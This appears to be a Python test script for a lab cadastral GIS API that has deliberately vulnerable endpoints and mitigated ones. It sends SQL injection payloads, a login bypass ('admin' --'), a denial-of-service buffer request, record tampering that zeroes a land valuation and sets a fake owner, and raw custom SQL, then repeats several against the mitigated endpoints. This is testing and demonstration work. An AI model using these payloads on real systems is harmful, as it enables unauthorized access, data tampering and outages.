import urllib.request
import json

def test(name, url, method='GET', data=None):
    try:
        req = urllib.request.Request(url, data=data, method=method)
        req.add_header('Content-Type', 'application/json')
        with urllib.request.urlopen(req) as resp:
            d = json.loads(resp.read().decode())
            count = d.get('total_predios') or d.get('total_registros') or len(d.get('predios', []))
            print(f"OK  [{resp.status}] {name:20} -> count: {count}")
    except Exception as e:
        print(f"ERR [---] {name:20} -> {e}")

def run_query(sql):
    req = urllib.request.Request('http://localhost:8020/api/v1/vulnerable/custom-sql', 
                                 data=json.dumps({'query': sql}).encode(), 
                                 headers={'Content-Type': 'application/json'}, 
                                 method='POST')
    with urllib.request.urlopen(req) as resp:
        return json.loads(resp.read().decode())

print("Extent 0101:", run_query("SELECT cod_sector, ST_Extent(objcad_lote_gemo)::text as ext FROM tg_lote WHERE cod_sector = '0101' GROUP BY cod_sector;"))
print("All sectors Extent:", run_query("SELECT ST_Extent(objcad_lote_gemo)::text as ext FROM tg_lote;"))
print("Line bbox Extent:", run_query("SELECT ST_Extent(ST_GeomFromText('LINESTRING(270000 8660000, 290000 8680000)', 32718))::text as ext;"))
print("Count matching:", run_query("SELECT count(*) as cnt FROM tg_lote WHERE objcad_lote_gemo && ST_GeomFromText('LINESTRING(270000 8660000, 290000 8680000)', 32718);"))
print("Count matching 0101:", run_query("SELECT count(*) as cnt FROM tg_lote WHERE cod_sector = '0101' AND objcad_lote_gemo && ST_GeomFromText('LINESTRING(270000 8660000, 290000 8680000)', 32718);"))
test('V1 Radio', 'http://localhost:8020/api/v1/vulnerable/predios/radio?x=278957&y=8667542&distancia=50)%20OR%20(1=1&sector=0101&srid=32718')
test('V2 Bbox', 'http://localhost:8020/api/v1/vulnerable/predios/bbox?wkt_geom=LINESTRING(270000%208660000,%20290000%208680000)&sector=0101')
test('V4 DoS', 'http://localhost:8020/api/v1/vulnerable/predios/analisis-expansion?buffer_metros=2500&quad_segs=192&cod_sector=0101')
test('V5 Modificar', 'http://localhost:8020/api/v1/vulnerable/ficha/geometria?id_lote=15010100000001&wkt_geom=GEOMETRYCOLLECTION(POINT(278957%208667542),%20LINESTRING(278957%208667542,%20279007%208667592))', method='POST')
test('V6 Depurar', 'http://localhost:8020/api/v1/vulnerable/predios/depurar-topologia?cod_sector=0101&tolerancia=5000.0&area_minima=1.0', method='POST')
test('DML Modificar', 'http://localhost:8020/api/v1/vulnerable/ficha/modificar?id_lote=15010100000000&nuevo_autovaluo=0&nuevo_titular=HACKER_TERRENOS_ILEGAL', method='POST')
test('Auth Login', 'http://localhost:8020/api/v1/vulnerable/auth/login?username=admin%27%20--&password=foo', method='POST')
test('Custom SQL', 'http://localhost:8020/api/v1/vulnerable/custom-sql', method='POST', data=b'{"query": "SELECT id_lote, cod_sector, area_grafica, tipo_suelo, ST_AsGeoJSON(ST_Transform(objcad_lote_gemo, 4326)) as geojson FROM tg_lote LIMIT 10;"}')

print("\n=== PROBANDO MODO MITIGADO ===")
test('V1 Radio (Mit)', 'http://localhost:8020/api/v1/mitigated/predios/radio?x=278957&y=8667542&distancia=50)%20OR%20(1=1&sector=0101&srid=32718')
test('V2 Bbox (Mit)', 'http://localhost:8020/api/v1/mitigated/predios/bbox?wkt_geom=LINESTRING(270000%208660000,%20290000%208680000)%27)%20OR%20(1=1&sector=0101')
test('V4 DoS (Mit)', 'http://localhost:8020/api/v1/mitigated/predios/analisis-expansion?buffer_metros=2500&quad_segs=192&cod_sector=0101')
test('V6 Depurar (Mit)', 'http://localhost:8020/api/v1/mitigated/predios/depurar-topologia?cod_sector=0101&tolerancia=5000.0&area_minima=1.0', method='POST')
